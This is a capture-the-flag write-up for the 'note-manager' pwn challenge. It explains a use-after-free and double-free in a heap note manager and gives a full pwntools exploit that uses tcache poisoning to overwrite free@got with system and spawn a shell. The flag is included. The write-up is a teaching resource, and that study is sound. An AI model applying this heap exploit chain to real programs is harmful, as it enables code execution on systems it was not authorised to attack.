---
title: note-manager
date: 2026-11-30
category: pwn
event: N0v4CTF 2026
standfirst: >-
  An eight-slot note manager. Deleting a note frees the chunk but leaves the slot marked as in use and the pointer live, which turns every operation into a use-after-free and makes double frees trivial.
summary: N0v4CTF 2026 · UAF, double free, tcache poison to free@got
solver: w6rst
files:
  - note_manager
  - libc.so.6
  - ld-linux-x86-64.so.2
checksec:
  relro: Partial
  canary: true
  nx: true
  pie: false
  rpath: none
  runpath: $ORIGIN
  fortify: false
---

## 1. Initial Analysis

Menu: `1 Add note`, `2 Edit note`, `3 Show note`, `4 Delete note`,
`5 Exit`. Prompts are `Index: `, `Size: `, `Content: `.

Global slot table, stride `0x18`, eight entries:

```text
0x4040c0  ptr   (8 bytes)
0x4040c8  size  (8 bytes)
0x4040d0  used  (4 bytes, 1 after add)
```

Index validation rejects `< 0` and `> 7`. Add accepts `0x10 <= size <= 0x500`,
calls `malloc(size)`, stores ptr/size, sets `used = 1`, then
`read(0, ptr, size)`.

## 2. Program Analysis

```c
add     malloc(size); read(0, ptr, size)
edit    read(0, ptr, size)          // uses the stored size
show    write(1, ptr, size)
delete  free(ptr)                   // nothing else
```

Because `delete` never clears the slot, a freed chunk remains reachable:
`edit` and `show` still work on it, and `delete` can free it again. There is
no allocation size mismatch or overflow in `add` itself; the bug is entirely
in the lifetime management.

## 3. Vulnerability Analysis

`FUN_0040180b` (delete) is:

```asm
call free([0x4040c0 + idx*0x18])
puts("Deleted.")
```

No `used = 0`, no `ptr = NULL`. Consequences:

* **Double free.** Selecting the same index twice calls `free` on the same
  chunk twice. The `used` guard still passes.
* **UAF read.** `show` after `delete` leaks the freed chunk's contents. For a
  tcache chunk that is the safe-linked `fd` and the `key`; for an unsorted-bin
  chunk it is a `main_arena` pointer.
* **UAF write.** `edit` after `delete` rewrites the freed chunk's `fd`, which
  is tcache poisoning, and can clear the tcache `key` to bypass the
  double-free check.
* **Stale size.** `edit`/`show` trust the stored size, so a freed large chunk
  reallocated as a small one can still be written with the old, larger size.

glibc 2.39 has safe-linking, so a tcache `fd` must be stored as
`ptr ^ (chunk_addr >> 12)`. The UAF read provides the value needed for that
key.

## 4. Exploitation Strategy

1. Allocate a `0x500` chunk (larger than tcache, so it goes to the unsorted
   bin) plus three `0x80` chunks to keep the heap layout stable.
2. Free the `0x500` chunk and `show` it. The unsorted-bin `fd`/`bk` is a
   `main_arena` pointer, so `libc.address = leak - 0x204b20` for this libc.
3. Free two `0x80` chunks and `show` the second. Its `fd` is the safe-linked
   encoding of a null next pointer, i.e. `chunk_addr >> 12`. Shifting left by
   12 recovers the heap page used as the safe-linking key.
4. `edit` the tcache head and rewrite its `fd` to `free@got`, encoded with
   `ptr ^ (heap_page >> 12)`.
5. Two allocs pop the tcache list: the first returns the original chunk (store
   `"/bin/sh"`), the second returns `free@got` (store `system`).
6. Delete the note holding `"/bin/sh"`. `free(ptr)` now resolves to `system`,
   so it executes `system("/bin/sh")`.

`free@got` is chosen instead of a hook because glibc 2.39 removed
`__free_hook`; Partial RELRO makes the GOT a valid target.

## 5. Exploit Development

Menu wrappers:

```python
def add(idx, size, data):
    sla(b'> ', b'1')
    sla(b'Index: ', str(idx).encode())
    sla(b'Size: ', str(size).encode())
    sa(b'Content: ', data)

def edit(idx, data):
    sla(b'> ', b'2')
    sla(b'Index: ', str(idx).encode())
    sa(b'Content: ', data)

def show(idx, size=None):
    sla(b'> ', b'3')
    sla(b'Index: ', str(idx).encode())
    io.recvuntil(b'Content: ')
    return io.recvn(size) if size else io.recvuntil(b'\n', drop=True)

def delete(idx):
    sla(b'> ', b'4')
    sla(b'Index: ', str(idx).encode())
```

Content is sent with `sa` (no newline) because the program uses `read`, not
`fgets`; a trailing newline would become part of the note.

Heap and libc leaks, then poison:

```python
add(0, 0x500, b'A' * 0x80)
add(1, 0x80, b'B' * 8)
add(2, 0x80, b'B' * 8)
add(3, 0x80, b'B' * 8)

delete(0)
libc.address = u64(show(0)[:8].ljust(8, b'\x00')) - 0x204b20

delete(2)
delete(1)
heap = u64(show(2)[:8].ljust(8, b'\x00')) << 12

edit(1, p64((heap >> 12) ^ elf.got['free']))
add(4, 0x80, b'/bin/sh\x00')
add(5, 0x80, p64(libc.sym['system']))
delete(4)
```

## 6. Final Exploit

```python title="exploit.py"
from pwn import *

def start(argv=[], *a, **kw):
    if args.GDB:
        return gdb.debug([exe] + argv, gdbscript=gdbscript, *a, **kw)
    elif args.REMOTE:
        return remote(sys.argv[1], sys.argv[2], *a, **kw)
    else:
        return process([exe] + argv, *a, **kw)

gdbscript = '''
init-pwndbg
set follow-fork-mode parent
set follow-exec-mode same
continue
'''.format(**locals())

exe = './note_manager_patched'
elf = context.binary = ELF(exe, checksec=False)
context.terminal = ['tmux', 'splitw', '-h']
context.log_level = 'debug'

def logleak(name, val):  log.success(name+' = %#x' % val)
def loglibc(): log.success('libc addr = %#x' % libc.address)
def logbase(): log.success('pie addr = %#x' % elf.address)
def sa(delim,data): return io.sendafter(delim,data)
def sla(delim,line): return io.sendlineafter(delim,line)
def sl(line): return io.sendline(line)
def mangle(heap_base, ptr):return (heap_base >> 12) ^ ptr
def demangle(mangled_ptr, heap_base):return (heap_base >> 12) ^ mangled_ptr

# ===========================================================
#                    EXPLOIT GOES HERE
# ===========================================================

# Lib-C library, can use pwninit/patchelf to patch binary
libc = ELF("./libc.so.6")
ld = ELF("./ld-linux-x86-64.so.2")

offset = 72

io = start()

def add(idx, size, data):
    sla(b'> ', b'1')
    sla(b'Index: ', str(idx).encode())
    sla(b'Size: ', str(size).encode())
    sa(b'Content: ', data)

def edit(idx, data):
    sla(b'> ', b'2')
    sla(b'Index: ', str(idx).encode())
    sa(b'Content: ', data)

def show(idx, size=None):
    sla(b'> ', b'3')
    sla(b'Index: ', str(idx).encode())
    io.recvuntil(b'Content: ')
    if size is None:
        return io.recvuntil(b'\n', drop=True)
    return io.recvn(size)

def delete(idx):
    sla(b'> ', b'4')
    sla(b'Index: ', str(idx).encode())

def quit():
    sla(b'> ', b'5')

add(0, 0x500, b'A'*0x80)
add(1,0x80, b'B'*0x8)
add(2,0x80, b'B'*0x8)
add(3,0x80, b'B'*0x8)
delete(0)

leak = show(0)[0:8]
leak = u64(leak.ljust(8, b'\x00'))
libc.address = leak - 0x204b20
logleak("leak", leak)
loglibc()

delete(2)
delete(1)
heap_leak = show(2)[0:8]
heap_leak = u64(heap_leak.ljust(8, b'\x00')) << 12
logleak("heap_leak", heap_leak)

system = libc.sym['system']
binsh = next(libc.search(b'/bin/sh\x00'))
got_puts = elf.got['free']
edit(1, p64(mangle(heap_leak,got_puts)))

add(4,0x80, b'/bin/sh\x00')
add(5,0x80, p64(system))
delete(4)


io.interactive()
#NVR{st1cky_n0tes_4r3_d4ng3r0us}
```

## 7. Conclusion

One missing assignment (`used = 0; ptr = NULL`) removes every lifetime
guarantee the manager relies on. The exploit is a standard tcache poisoning:
unsorted bin for libc, safe-linked null `fd` for the heap key, then redirect
the tcache list at `free@got`. The glibc 2.39 detail that decides the target
is the removal of `__free_hook`; the writable GOT is the replacement.

The practical pitfall is the safe-linking key. Without the heap leak, the
poisoned `fd` decodes to garbage and `malloc` crashes. The second UAF read is
not optional.

## Related

- [[Heap Exploitation Overview]]
- [[tcache and Safe-Linking]]
- [[Libc Identification and Offsets]]
- [[Pwn-Index]]
